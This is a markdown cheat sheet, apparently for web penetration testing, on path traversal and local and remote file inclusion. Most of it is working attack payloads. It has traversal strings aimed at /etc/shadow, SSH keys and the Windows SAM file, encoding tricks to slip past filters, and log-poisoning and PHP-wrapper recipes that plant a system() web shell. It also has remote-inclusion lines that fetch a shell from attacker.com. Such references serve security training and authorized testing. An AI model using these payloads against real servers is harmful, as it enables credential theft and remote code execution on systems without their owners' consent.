# 📂 Path Traversal / LFI / RFI

## Overview

Path traversal (directory traversal) allows attackers to read files outside the intended web root. Local File Inclusion (LFI) can lead to code execution, while Remote File Inclusion (RFI) allows loading external scripts.

---

## Basic Payloads

```
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/shadow

# URL encoded
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd   (double encoded)

# Null byte (old PHP)
../../../../etc/passwd%00
../../../../etc/passwd%00.jpg

# Windows
..\..\..\windows\win.ini
..\..\..\..\windows\system32\drivers\etc\hosts

# Absolute path
/etc/passwd
/var/www/html/config.php
```

---

## Common Parameter Names

```
?file=
?path=
?page=
?include=
?document=
?folder=
?root=
?pg=
?style=
?template=
?lang=
?pdf=
?view=
```

---

## Useful Files to Read

### Linux

```
/etc/passwd
/etc/shadow
/etc/hosts
/etc/crontab
/proc/self/environ       ← may contain env vars / secrets
/proc/self/cmdline
/proc/self/fd/0
/var/log/apache2/access.log   ← for log poisoning
/var/log/nginx/access.log
~/.bash_history
~/.ssh/id_rsa
~/.ssh/authorized_keys
/var/www/html/config.php
/home/USER/.bashrc
```

### Windows

```
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\Windows\system32\config\SAM
C:\xampp\htdocs\config.php
C:\boot.ini
```

---

## Filter Bypass Techniques

```
# Remove ../  → use ....//
....//....//....//etc/passwd

# Strip traversal once → double it
....\/....\/etc/passwd

# URL encoding
%2e%2e%2f = ../
%2e%2e/   ← mix encoded and plain

# Non-standard encodings
..%c0%af (UTF-8 overlong encoding)
..%c1%9c

# Path normalization
/var/www/images/../../../etc/passwd
```

---

## LFI to RCE Techniques

### 1. Log Poisoning

```bash
# Inject PHP into Apache access log
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/

# Now include the log
http://target.com/page?file=/var/log/apache2/access.log&cmd=id
```

### 2. PHP Session File

```bash
# If you control a PHP session value
Cookie: PHPSESSID=abc123
# Session stored at: /var/lib/php/sessions/sess_abc123
# Include it:
?file=/var/lib/php/sessions/sess_abc123
```

### 3. /proc/self/environ Injection

```bash
# Inject via User-Agent
User-Agent: <?php system($_GET['cmd']); ?>
# Include:
?file=/proc/self/environ&cmd=id
```

### 4. PHP Wrappers

```
# Read PHP source code (base64)
?file=php://filter/convert.base64-encode/resource=index.php

# Execute PHP
?file=data://text/plain,<?php system('id'); ?>
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==

# Input wrapper
?file=php://input
# POST: <?php system('id'); ?>

# Zip wrapper (if file upload exists)
?file=zip://uploads/shell.zip#shell.php

# Expect wrapper (if enabled)
?file=expect://id
```

---

## RFI (Remote File Inclusion)

```
?page=http://attacker.com/shell.txt
?file=http://attacker.com/shell.txt
?include=ftp://attacker.com/shell.txt
```

*Requires `allow_url_include = On` in PHP config.*

---

## Checklist

- [ ] Find all parameters that load files or pages
- [ ] Try basic `../../../etc/passwd`
- [ ] Try URL-encoded variants
- [ ] Try Windows-style traversal with backslash
- [ ] Test PHP wrappers (`php://filter`, `data://`)
- [ ] Try log poisoning for RCE
- [ ] Test `/proc/self/environ` for header injection → RCE
- [ ] Try RFI with remote URL
- [ ] Check for null byte bypasses (old PHP)

---

## References

- [PortSwigger Path Traversal Labs](https://portswigger.net/web-security/file-path-traversal)
- [PayloadsAllTheThings - LFI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)
- [HackTricks - LFI / Path Traversal](https://book.hacktricks.xyz/pentesting-web/file-inclusion)
